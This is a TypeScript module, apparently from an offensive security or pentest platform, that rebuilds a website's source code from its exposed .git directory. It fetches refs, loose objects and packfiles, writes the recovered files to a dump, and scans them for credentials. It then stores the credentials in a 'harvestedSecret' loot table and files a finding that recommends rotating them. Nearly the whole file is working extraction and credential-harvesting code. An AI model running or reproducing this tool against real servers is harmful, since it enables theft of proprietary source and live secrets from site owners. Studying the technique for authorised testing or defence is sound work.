/**
 * Bounded recovery of source files from an exposed `.git` directory.
 *
 * Loose objects only (packfiles are a later step). Traversal starts at the
 * current HEAD/packed refs, follows commit -> tree references, inflates text
 * blobs within caps, stores them under a Loot zip, and indexes detected
 * secrets. Anything larger or malformed stops cleanly and reports the cap.
 */
import { mkdir, mkdtemp, rm, writeFile } from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import { inflateSync } from "node:zlib";
import { prisma } from "../db";
import { accessFingerprint, sealSecret } from "../campaigns/vault";
import { recordDetectedSecret } from "../loot/credentials";
import { detectSecrets } from "../scanners/secrets";
import { dumpDirectory } from "../exploits/db-dump";
import { fetchPublicBuffer } from "../util/public-fetch";
const TIMEOUT_MS = 10_000;
const MAX_OBJECT_BYTES = 1_500_000;
const MAX_FILE_BYTES = 512 * 1024;
const MAX_TOTAL_BYTES = 12 * 1024 * 1024;
const MAX_OBJECTS = 800;
const MAX_FILES = 250;
const MAX_DEPTH = 10;
const MAX_REFS = 5;
const WALL_MS = 150_000;
const MAX_SECRETS = 25;
const MAX_PACK_BYTES = 8 * 1024 * 1024;
const MAX_PACKS = 2;

type PackContext = {
  git: { readObject: (args: { fs: unknown; dir: string; oid: string; format: "content" }) => Promise<{ type: string; object: Buffer }> };
  dir: string;
  packFiles: string[];
};

async function setupPacks(base: string): Promise<PackContext | null> {
  const info = await fetchText(base, "/.git/objects/info/packs", 512_000);
  let names = [...(info ?? "").matchAll(/^P\s+(pack-[0-9a-f]{40}\.pack)\s*$/gim)].map((match) => match[1]!);
  if (!names.length) {
    const listing = await fetchText(base, "/.git/objects/pack/", 512_000);
    names = [...new Set([...(listing ?? "").matchAll(/(pack-[0-9a-f]{40}\.pack)/g)].map((match) => match[1]!))];
  }
  if (!names.length) return null;
  const dir = await mkdtemp(path.join(os.tmpdir(), "parasiite-git-"));
  const objectDir = path.join(dir, ".git", "objects", "pack");
  await mkdir(objectDir, { recursive: true });
  const packFiles: string[] = [];
  for (const name of names.slice(0, MAX_PACKS)) {
    const pack = await fetchBytes(`${base}/.git/objects/pack/${name}`, MAX_PACK_BYTES);
    const index = await fetchBytes(`${base}/.git/objects/pack/${name.replace(/\.pack$/, ".idx")}`, MAX_PACK_BYTES);
    if (!pack || !index) continue;
    await writeFile(path.join(objectDir, name), pack);
    await writeFile(path.join(objectDir, name.replace(/\.pack$/, ".idx")), index);
    packFiles.push(name);
  }
  if (!packFiles.length) {
    await rm(dir, { recursive: true, force: true }).catch(() => null);
    return null;
  }
  const git = (await import("isomorphic-git")).default as unknown as PackContext["git"];
  return { git, dir, packFiles };
}

async function readPacked(ctx: PackContext, sha: string): Promise<GitObject | null> {
  const fs = await import("node:fs");
  try {
    const result = await ctx.git.readObject({ fs, dir: ctx.dir, oid: sha, format: "content" });
    if (!["commit", "tree", "blob", "tag"].includes(result.type)) return null;
    return { type: result.type as GitObject["type"], content: Buffer.from(result.object) };
  } catch {
    return null;
  }
}

export type GitObject = { type: "commit" | "tree" | "blob" | "tag"; content: Buffer };

export function parseGitObject(raw: Buffer): GitObject | null {
  const nul = raw.indexOf(0);
  if (nul <= 0) return null;
  const header = raw.subarray(0, nul).toString("utf8");
  const space = header.indexOf(" ");
  if (space <= 0) return null;
  const type = header.slice(0, space);
  const declared = Number(header.slice(space + 1));
  const content = raw.subarray(nul + 1);
  if (!["commit", "tree", "blob", "tag"].includes(type)) return null;
  if (!Number.isInteger(declared) || declared !== content.length) return null;
  return { type: type as GitObject["type"], content };
}

export function parseTree(content: Buffer): Array<{ mode: string; name: string; sha: string }> {
  const entries: Array<{ mode: string; name: string; sha: string }> = [];
  let cursor = 0;
  while (cursor < content.length) {
    const space = content.indexOf(0x20, cursor);
    const nul = space >= 0 ? content.indexOf(0, space + 1) : -1;
    if (space < 0 || nul < 0 || nul + 21 > content.length) break;
    const mode = content.subarray(cursor, space).toString("utf8");
    const name = content.subarray(space + 1, nul).toString("utf8");
    const sha = content.subarray(nul + 1, nul + 21).toString("hex");
    entries.push({ mode, name, sha });
    cursor = nul + 21;
  }
  return entries;
}

export function parseCommitTree(content: Buffer): string | null {
  return /^tree ([0-9a-f]{40})$/m.exec(content.toString("utf8"))?.[1] ?? null;
}

function isProbablyText(buffer: Buffer): boolean {
  const sample = buffer.subarray(0, 4_096);
  if (sample.includes(0)) return false;
  let printable = 0;
  for (const byte of sample) {
    if (byte === 9 || byte === 10 || byte === 13 || (byte >= 32 && byte <= 126)) printable++;
  }
  return sample.length === 0 || printable / sample.length > 0.85;
}

async function fetchBytes(url: string, limit: number): Promise<Buffer | null> {
  const fetched = await fetchPublicBuffer(url, { maxBytes: limit, timeoutMs: TIMEOUT_MS });
  return fetched?.buffer ?? null;
}

async function fetchText(base: string, gitPath: string, limit = 65_536): Promise<string | null> {
  const buffer = await fetchBytes(`${base}${gitPath}`, limit);
  return buffer ? buffer.toString("utf8") : null;
}

async function currentRefs(base: string): Promise<string[]> {
  const refs = new Set<string>();
  const head = await fetchText(base, "/.git/HEAD");
  const branch = head ? /ref:\s+refs\/heads\/([A-Za-z0-9._/-]+)/.exec(head)?.[1] : null;
  if (branch) {
    const sha = (await fetchText(base, `/.git/refs/heads/${branch}`))?.trim().match(/^[0-9a-f]{40}$/)?.[0];
    if (sha) refs.add(sha);
  } else if (head && /^[0-9a-f]{40}\s*$/m.test(head.trim())) {
    refs.add(head.trim().slice(0, 40));
  }
  const packed = await fetchText(base, "/.git/packed-refs", 512_000);
  for (const match of (packed ?? "").matchAll(/^([0-9a-f]{40})\s+refs\/(?:heads|tags)\//gm)) {
    refs.add(match[1]!);
  }
  const logs = await fetchText(base, "/.git/logs/HEAD", 512_000);
  for (const match of (logs ?? "").matchAll(/^([0-9a-f]{40})\s/gm)) refs.add(match[1]!);
  for (const branchName of ["main", "master", "dev"]) {
    const sha = (await fetchText(base, `/.git/refs/heads/${branchName}`))?.trim().match(/^[0-9a-f]{40}$/)?.[0];
    if (sha) refs.add(sha);
    if (refs.size >= MAX_REFS) break;
  }
  return [...refs].slice(0, MAX_REFS);
}

export type GitRepoResult = {
  recovered: boolean;
  base: string;
  refs: number;
  objects: number;
  commits: number;
  trees: number;
  files: number;
  bytes: number;
  secrets: number;
  dumpId: string | null;
  findingId: string | null;
  capped: string | null;
  note: string;
};

export async function recoverGitRepository(input: {
  base: string;
  hostname: string;
  userId: string;
  scanId: string;
}): Promise<GitRepoResult> {
  const result: GitRepoResult = {
    recovered: false, base: input.base, refs: 0, objects: 0, commits: 0, trees: 0,
    files: 0, bytes: 0, secrets: 0, dumpId: null, findingId: null, capped: null, note: "",
  };
  const roots = await currentRefs(input.base);
  if (!roots.length) {
    return { ...result, note: "No commit refs were readable; the repository may be empty." };
  }

  let packs: PackContext | null = null;
  try {
    packs = await setupPacks(input.base);
  } catch {
    packs = null;
  }
  const cleanupPacks = async (): Promise<void> => {
    if (!packs) return;
    await rm(packs.dir, { recursive: true, force: true }).catch(() => null);
    packs = null;
  };

  const seen = new Set<string>();
  const files: Array<{ path: string; content: Buffer }> = [];
  const secrets: Array<{ provider: string; label: string; masked: string; secret: string; detectorId: string; type: string; path: string }> = [];
  let objects = 0;
  let packedObjects = 0;
  let commits = 0;
  let trees = 0;
  const deadline = Date.now() + WALL_MS;

  const objectAt = async (sha: string): Promise<GitObject | null> => {
    if (objects >= MAX_OBJECTS) {
      result.capped ??= "objects";
      return null;
    }
    if (Date.now() > deadline) {
      result.capped ??= "time";
      return null;
    }
    const key = sha.toLowerCase();
    if (!/^[0-9a-f]{40}$/.test(key) || seen.has(key)) return null;
    objects++;
    if (packs) {
      const packed = await readPacked(packs, key);
      if (packed) {
        seen.add(key);
        packedObjects++;
        return packed;
      }
    }
    const compressed = await fetchBytes(`${input.base}/.git/objects/${key.slice(0, 2)}/${key.slice(2)}`, MAX_OBJECT_BYTES);
    if (!compressed) return null;
    try {
      const parsed = parseGitObject(inflateSync(compressed, { maxOutputLength: MAX_OBJECT_BYTES }));
      if (parsed) seen.add(key);
      return parsed;
    } catch {
      return null;
    }
  };

  const walkTree = async (sha: string, prefix: string, depth: number): Promise<void> => {
    if (depth > MAX_DEPTH) {
      result.capped ??= "depth";
      return;
    }
    if (files.length >= MAX_FILES) {
      result.capped ??= "files";
      return;
    }
    if (Date.now() > deadline) {
      result.capped ??= "time";
      return;
    }
    const tree = await objectAt(sha);
    if (!tree || tree.type !== "tree") return;
    trees++;
    for (const entry of parseTree(tree.content)) {
      if (files.length >= MAX_FILES) {
        result.capped ??= "files";
        return;
      }
      if (Date.now() > deadline) {
        result.capped ??= "time";
        return;
      }
      if (!/^[0-9A-Za-z._/-]{1,200}$/.test(entry.name) || entry.name.includes("..")) continue;
      const entryPath = `${prefix}${entry.name}`;
      if (entry.mode === "40000" || entry.mode === "040000") {
        await walkTree(entry.sha, `${entryPath}/`, depth + 1);
        continue;
      }
      if (!["100644", "100755", "120000"].includes(entry.mode)) continue;
      const blob = await objectAt(entry.sha);
      if (!blob || blob.type !== "blob" || blob.content.length > MAX_FILE_BYTES) continue;
      if (!isProbablyText(blob.content)) continue;
      if (result.bytes + blob.content.length > MAX_TOTAL_BYTES) {
        result.capped = "total-bytes";
        return;
      }
      files.push({ path: entryPath.slice(0, 240), content: blob.content });
      result.bytes += blob.content.length;
      if (secrets.length < MAX_SECRETS) {
        for (const detected of detectSecrets(blob.content.toString("utf8"))) {
          if (secrets.length >= MAX_SECRETS) break;
          if (!secrets.some((entrySecret) => entrySecret.masked === detected.masked)) {
            secrets.push({ ...detected, path: entryPath });
          }
        }
      }
    }
  };

  for (const root of roots) {
    if (objects >= MAX_OBJECTS || Date.now() > deadline || files.length >= MAX_FILES) {
      result.capped ??= objects >= MAX_OBJECTS ? "objects" : files.length >= MAX_FILES ? "files" : "time";
      break;
    }
    const commit = await objectAt(root);
    if (!commit || commit.type !== "commit") continue;
    commits++;
    const treeSha = parseCommitTree(commit.content);
    if (treeSha) await walkTree(treeSha, "", 0);
  }
  result.refs = roots.length;
  result.objects = objects;
  result.commits = commits;
  result.trees = trees;
  result.files = files.length;
  result.recovered = files.length > 0;
  if (!result.recovered) {
    await cleanupPacks();
    return { ...result, note: "Refs were readable but no text blobs could be read from loose or packed objects." };
  }

  const dump = await prisma.sqlDump.create({
    data: {
      userId: input.userId,
      scanId: input.scanId,
      target: `${input.base}/.git [repo]`,
      kind: "GIT",
      profile: "REPO",
      database: "git",
      status: "RUNNING",
      tablesJson: "[]",
    },
    select: { id: true },
  });
  result.dumpId = dump.id;
  const dir = path.join(dumpDirectory(), dump.id);
  try {
    await mkdir(dir, { recursive: true });
    const manifestFiles: Array<{ path: string; file: string; bytes: number }> = [];
    for (const [index, file] of files.entries()) {
      const flat = `${String(index + 1).padStart(3, "0")}_${file.path.replace(/[^A-Za-z0-9._-]+/g, "_").slice(0, 80)}`;
      await writeFile(path.join(dir, flat), file.content);
      manifestFiles.push({ path: file.path, file: flat, bytes: file.content.length });
    }
    await writeFile(
      path.join(dir, "manifest.json"),
      JSON.stringify({
        base: input.base, hostname: input.hostname, generatedAt: new Date().toISOString(),
        refs: result.refs, objects: result.objects, commits: result.commits, trees: result.trees,
        files: manifestFiles, totalFiles: manifestFiles.length, totalBytes: result.bytes,
        secrets: secrets.length, capped: result.capped,
      }, null, 2),
    );
    await writeFile(
      path.join(dir, "schema.md"),
      [
        `# Recovered .git source: ${input.hostname}`,
        "",
        `- Files: ${result.files}`,
        `- Bytes: ${result.bytes}`,
        `- Commits: ${result.commits}`,
        `- Trees: ${result.trees}`,
        result.capped ? `- Stopped at cap: ${result.capped}` : "- Completed within caps",
        "",
        ...manifestFiles.map((file) => `- ${file.path} (${file.bytes} bytes → ${file.file})`),
      ].join("\n"),
    );
    await prisma.sqlDump.update({
      where: { id: dump.id },
      data: {
        status: result.capped ? "PARTIAL" : "DONE",
        truncatedReason: result.capped,
        database: "git",
        tablesJson: JSON.stringify(manifestFiles.map((file) => ({ name: file.path, rows: 0, bytes: file.bytes, file: file.file }))),
        totalTables: result.files,
        totalRows: result.files,
        bytes: result.bytes,
        finishedAt: new Date(),
      },
    });
  } catch (error) {
    await prisma.sqlDump.update({
      where: { id: dump.id },
      data: {
        status: "ERROR",
        error: (error instanceof Error ? error.message : "Git dump write failed.").slice(0, 1000),
        finishedAt: new Date(),
      },
    }).catch(() => null);
    throw error;
  }

  for (const detected of secrets) {
    try {
      const fingerprint = accessFingerprint(detected.detectorId, "", detected.secret);
      const exists = await prisma.harvestedSecret.findUnique({
        where: { userId_detectorId_fingerprint: { userId: input.userId, detectorId: detected.detectorId, fingerprint } },
        select: { id: true },
      });
      if (!exists) {
        await prisma.harvestedSecret.create({
          data: {
            userId: input.userId,
            scanId: input.scanId,
            sourceUrl: `${input.base}/.git (${detected.path})`,
            detectorId: detected.detectorId,
            provider: detected.provider,
            label: detected.label,
            type: detected.type,
            masked: detected.masked,
            fingerprint,
            ciphertext: sealSecret(detected.secret),
            validationStatus: "UNVALIDATED",
          },
        });
      }
      await recordDetectedSecret({ userId: input.userId, sourceKind: "GIT", sourceUrl: `${input.base}/.git (${detected.path})`, detected }).catch(() => false);
      result.secrets++;
    } catch {
      /* vault or duplicate race */
    }
  }

  const finding = await prisma.finding.create({
    data: {
      scanId: input.scanId,
      severity: secrets.length ? "HIGH" : "MEDIUM",
      category: "Exposure",
      title: `Recovered source from exposed .git (${input.hostname})`,
      description:
        "Source files were recoverable from loose Git objects at the exposed .git directory. " +
        "Review the recovered zip for embedded credentials and internal endpoints, and rotate anything live.",
      evidence: [
        `Base: ${input.base}`,
        `Refs: ${result.refs}; commits: ${result.commits}; trees: ${result.trees}; objects: ${result.objects}`,
        `Recovered: ${result.files} file(s), ${result.bytes} bytes`,
        result.capped ? `Stopped at cap: ${result.capped}` : "Completed within caps",
        secrets.length ? `Secrets:\n${secrets.map((entry) => `  - ${entry.path}: [${entry.provider}] ${entry.masked}`).join("\n")}` : "No secret-shaped material detected",
      ].join("\n").slice(0, 4_000),
    },
    select: { id: true },
  });
  result.findingId = finding.id;
  result.note = packedObjects
    ? "Source recovered from loose and packed Git objects."
    : "Source recovered from loose Git objects.";
  await cleanupPacks();
  return result;
}
